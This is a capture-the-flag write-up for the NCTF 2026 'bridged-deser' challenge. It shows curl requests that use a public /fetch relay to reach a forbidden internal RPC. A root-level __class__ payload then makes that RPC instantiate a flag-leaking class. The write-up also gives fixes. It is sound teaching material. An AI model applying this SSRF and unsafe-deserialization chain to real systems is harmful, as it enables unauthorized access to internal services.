---
title: "NCTF 2026: bridged-deser (SSRF bridge + unsafe deserialization)"
description: "A public endpoint acts as a bridge to an internal RPC, which deserializes without caution."
date: 2026-11-30 11:50:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Misc / Web (500 pts) |
| **Flag** | `NCTF{3adcc50750b7fb1da927cf17}` |
| **Solved By** | **5KY11D01** |

---

![bridged-deser: overview](/assets/img/posts/nctf/nctf-bridged-deser-01-brief.svg){: .shadow .rounded-10 }


### bridged-deser write-up

A public `/fetch` endpoint acts as a **bridge** to an internal RPC that refuses direct access, and that RPC has an **unsafe deserializer**. The chain: use `/fetch` to reach `/internal/rpc`, then trigger class instantiation via a magic `__class__` key at the body root.

> The instance URL below is per-player and ephemeral.
{: .prompt-info }

#### Reconnaissance

```bash
curl -s https://d2twksln5p543dqt.t.ctf.tg/
# {"fetch":"/fetch?url=<path>&body=<json>","note":"internal RPC is not reachable directly","service":"bridged-deser"}
```

Probing `url` with internal paths:

```
/status       => {"status":"ok"}
/internal/rpc => {"result":"record: "}
```

`/internal/rpc` is `403 Forbidden` when hit directly, but reachable through `/fetch`: the relay adds an implicit trust that unlocks the internal surface (the "bridge").

#### Understanding the RPC

The RPC reads a `body` JSON. Only the `value` key is used, and it returns `"record: " + str(value)`:

```
{"value":[1,2,3]}   -> {"result":"record: [1, 2, 3]"}
{"value":{"a":1}}   -> {"result":"record: {'a': 1}"}
```

The Python-style `{'a': 1}` confirms a Python backend doing `"record: " + str(value)`.

#### The deserialization point

Magic keys inside `value` do nothing (they are just stringified). The insight is to place the magic key at the **root** of the body, where a custom decoder reacts to `__class__`:

```bash
curl -s "https://d2twksln5p543dqt.t.ctf.tg/fetch?url=%2Finternal%2Frpc&body=%7B%22__class__%22%3A%22FlagDumper%22%7D"
# {"result":"NCTF{3adcc50750b7fb1da927cf17}"}
```

Placing `{"__class__":"FlagDumper"}` at the root makes the server **instantiate** `FlagDumper`, whose construction leaks the flag. An unknown class name reveals the allow-list:

```
{"__class__":"Flag"} -> {"error":"unknown class","registry":["FlagDumper","Record"]}
```

**Flag:** `NCTF{3adcc50750b7fb1da927cf17}`

#### The logic and the flaws

Two flaws chain. (1) **SSRF / trust bridge:** the public `/fetch` relays to an internal `/internal/rpc` that refuses direct access (403); the relay implicitly grants trust, reaching a surface meant to be private. (2) **Unsafe deserialization:** the RPC decodes the body JSON with a mechanism that instantiates an arbitrary registered class on seeing a root `__class__` key, and `FlagDumper` leaks the flag on construction. The double trap: the dangerous handling is at the body root (not under `value`), and the decoder uses only `__class__` (not the magic keys of common libraries).

#### How to fix every flaw

- **Deserialization:** never instantiate a class from user input. Drop any `__class__`/`py/object` mechanism; map JSON to objects with a strict schema (pydantic, marshmallow, validated dataclasses). An allow-list is not enough if an allowed class has a dangerous side effect, so audit each class's construction.
- **Bridge / SSRF:** the relay must not reach sensitive internal endpoints. Strict allow-list of paths/hosts, reject anything like `/internal/*`, and do not base an endpoint's authorization on request provenance. Authenticate `/internal/rpc` with a real secret (token, mTLS) checked on every call.
- The internal RPC should never expose a `FlagDumper`-style class: secrets must not be reachable through plain object instantiation.


![bridged-deser: exploit run](/assets/img/posts/nctf/nctf-bridged-deser-02-run.svg){: .shadow .rounded-10 }

---

*Challenge solved by **5KY11D01***
